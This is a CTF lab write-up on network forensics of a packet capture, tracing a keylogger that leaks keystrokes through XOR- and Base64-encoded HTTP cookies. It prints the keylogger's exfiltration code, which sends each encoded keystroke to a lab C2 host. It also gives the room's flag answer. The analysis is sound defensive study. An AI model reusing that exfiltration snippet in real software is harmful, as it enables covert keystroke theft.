# Packed Light

![122 Packed Light](../assets/hh-packedlight-0f0e8f8b.jpg)

- **Room:** https://tryhackme.com/room/hh-packedlight-0f0e8f8b
- **Difficulty:** Easy
- **Duration:** 60 min
- **Type:** Challenge — network forensics, PCAP analysis, covert C2 exfiltration in HTTP cookies; Hacker Holidays 2026, Day 4
- **Creator:** Not stated on the room page
- **Official description:** "Tiny packets. Odd hours. Suspiciously regular. Someone's smuggling out the data equivalent of a hotel towel every night, folded neatly inside traffic that looks ordinary until you decode it."

## Learning objectives

The room's official itinerary: analyze the provided capture for a covert communication channel, identify where the exfiltrated data is being hidden and reassemble it, then decode the recovered data and submit the flag. Skills exercised:

- Triage a packet capture and separate background noise from plaintext HTTP.
- Spot beaconing behaviour: small, regular requests to an unusual host and port.
- Recover a downloaded script from HTTP objects and read its exfiltration logic.
- Extract data hidden in HTTP headers (cookies) in capture order with `tshark`.
- Reverse Base64 encoding and single-byte XOR obfuscation.
- Recognise why hardcoded keys and per-character messages collapse "encryption" to a trivially breakable scheme.

## Tools used

Wireshark / `tshark` (with `capinfos`) for capture analysis, Python 3 for decoding. Optional: CyberChef.

## Diagrams

### One keystroke per cookie

```mermaid
flowchart TD
    A["Victim downloads /temp/updates.py<br/>byte-lotus-hotel.thm:8080"] --> B["pynput keylogger runs<br/>Byte Lotus Sync Service"]
    B --> C["Each keystroke XORed<br/>with key H0t3lSt@ff0NlyK3epS3cr3t!"]
    C --> D["Base64-encoded single byte"]
    D --> E["GET / with Cookie:<br/>hotel_sess_state=&lt;b64&gt;"]
    E --> F["30 requests, ~1 per second<br/>in traffic.pcapng"]
```

*Diagram: the keylogger ships one character per request, hidden in a session-looking cookie. Diagram created for this writeup.*

### Attack chain

```mermaid
flowchart LR
    A[Unzip task file<br/>traffic.pcapng] --> B[Filter http<br/>port 8080]
    B --> C[Export updates.py<br/>read key + cookie name]
    C --> D[tshark extract<br/>30 cookie values in order]
    D --> E[Base64-decode each<br/>XOR with 'H' 0x48]
    E --> F[Flag]
```

*Diagram: find the script, pull the cookies, decode. Diagram created for this writeup.*

## Methodology

There is no live target — the room provides a task file (a `.zip` containing `traffic.pcapng`), a short capture from the Byte Lotus guest network. A tip in the briefing points at a laptop pinging a random `:8080` address every second, with request headers that are "not a real app".

### 1. Triage the capture

```bash
unzip packed-light-forensics-*.zip
capinfos traffic.pcapng
tshark -r traffic.pcapng -q -z io,phs
```

The capture holds 1,348 packets over about 42 seconds. Most of it is background noise — TLS, QUIC, DNS, SSDP — but there are 62 plaintext HTTP frames, and plaintext is where a covert channel can be read directly.

### 2. Isolate the HTTP traffic

```bash
tshark -r traffic.pcapng -Y http -T fields \
  -e frame.number -e ip.src -e ip.dst \
  -e http.request.method -e http.request.uri \
  -e http.host -e http.user_agent
```

31 requests go to `byte-lotus-hotel.thm:8080`, and they split cleanly in two:

- **One** `GET /temp/updates.py` with a normal Chrome user agent — a script download.
- **Thirty** `GET /` requests, roughly one per second, with the hand-rolled user agent `Mozilla/5.0 (Windows NT 10.0; Win64; x64) ByteLotusClient/1.1` — a browser prefix with a fake product name bolted on. That is the beacon.

### 3. Recover and read the script

```bash
tshark -r traffic.pcapng --export-objects http,./httpobjs
cat httpobjs/updates.py
```

(In Wireshark: right-click the packet → Follow → HTTP Stream, or File → Export Objects → HTTP.) The script is a `pynput` keylogger disguised as a "Byte Lotus Sync Service". Its core logic:

```python
C2_URL = "http://byte-lotus-hotel.thm:8080/"

def getkey():
    p1 = "H0t3lSt@ff0Nly"
    p2 = "K3epS3cr3t!"
    return p1 + p2

def xor(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def sendltr(character):
    raw_bytes = character.encode('utf-8')
    encrypted = xor(raw_bytes, getkey().encode('utf-8'))
    b64_string = base64.b64encode(encrypted).decode('utf-8')
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) ByteLotusClient/1.1",
        "Cookie": f"hotel_sess_state={b64_string}"
    }
    requests.get(C2_URL, headers=headers, timeout=0.5)
```

Every keypress is XORed with the hardcoded key `H0t3lSt@ff0NlyK3epS3cr3t!`, Base64-encoded, and smuggled out as the value of a `hotel_sess_state` cookie.

The critical flaw: `sendltr()` is called **once per character**, so `raw_bytes` is always length 1 and the XOR loop index `i` is always 0. Every exfiltrated byte is XORed with only the first key character, `'H'` (0x48) — the rest of the 25-byte key is never used. The "encryption" is effectively single-byte XOR.

### 4. Extract the exfil cookies in order

```bash
tshark -r traffic.pcapng -Y "http.request.method==GET" \
  -T fields -e http.cookie \
  | grep hotel_sess_state \
  | sed 's/hotel_sess_state=//' > cookies.txt
wc -l cookies.txt   # 30
```

The values start `HA==`, `AA==`, `BQ==`, `Mw==`, `Hg==`, `ew==`, … — each is Base64 for exactly one byte (note the `==` padding).

### 5. Decode and reassemble

```python
import base64

key = "H0t3lSt@ff0NlyK3epS3cr3t!"
out = []
with open("cookies.txt") as f:
    for line in f:
        line = line.strip()
        if not line:
            continue
        raw = base64.b64decode(line)
        out.append(chr(raw[0] ^ ord(key[0])))   # only key[0] ('H') is ever used
print("".join(out))
```

```bash
python3 decode.py
# THM{V3r4_1s_w4tch1ng_0veR_y0u}
```

The 30 bytes reassemble in capture order into the flag directly — the victim was typing the flag while the keylogger phoned it home one character at a time. (CyberChef equivalent: strip the `hotel_sess_state=` prefix, then From Base64 → XOR with key `H`.)

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 Packed Light | What is the flag? | `THM{V3r4_1s_w4tch1ng_0veR_y0u}` |

Note: Verification — slug `hh-packedlight-0f0e8f8b`, Easy difficulty and 60 min duration are from the completed-room card; the official room page could not be fetched directly in this session (fetch timed out), so the briefing text, itinerary and single flag question were verified against public walkthroughs quoting the room, and Easy difficulty is corroborated by walkthroughs (one also lists 60 points; duration was not re-verified on the room page itself). Walkthroughs cite the same room under a different slug suffix (`hh-packedlight-02e5330c`) with identical content. The flag value agrees across two unredacted walkthroughs and was independently reproduced by Base64-decoding the 30 published cookie bytes and XORing with `0x48`; other walkthroughs redact the flag but agree on the capture, script, key, cookie name, 30 exfil requests and single-byte-XOR decode, with no conflicting flag value. The three itinerary items are objectives, not separate questions.

## Key takeaways

- **Beaconing stands out by rhythm, not size:** tiny, regular, identical requests to an unusual host/port — with a user agent that imitates a browser but isn't one — are a classic covert-channel tell.
- **Headers are a data channel:** a session-looking cookie carried the payload; a `GET /` with no query string and no body still moved 30 bytes out.
- **Per-message keystream reset destroys XOR:** sending one character per request meant only `key[0]` was ever used, collapsing a 25-byte key to single-byte XOR (`0x48`), breakable by inspection or by brute-forcing all 256 keys for printable output.
- **Plaintext HTTP C2 is fully replayable:** anyone with the capture can extract the cookies in order and reverse the encoding — Base64 is encoding, not encryption.
- **Leaving the implant in the webroot is an OPSEC blunder:** the served `updates.py` handed analysts the key, cookie name and algorithm, sparing any reversing.
- **Detection:** alert on outbound plain HTTP to non-allow-listed hosts, cookie values that change every request with no real session, fixed-interval beaconing, and processes registering global keyboard hooks.

## Sources

- Official room: https://tryhackme.com/room/hh-packedlight-0f0e8f8b
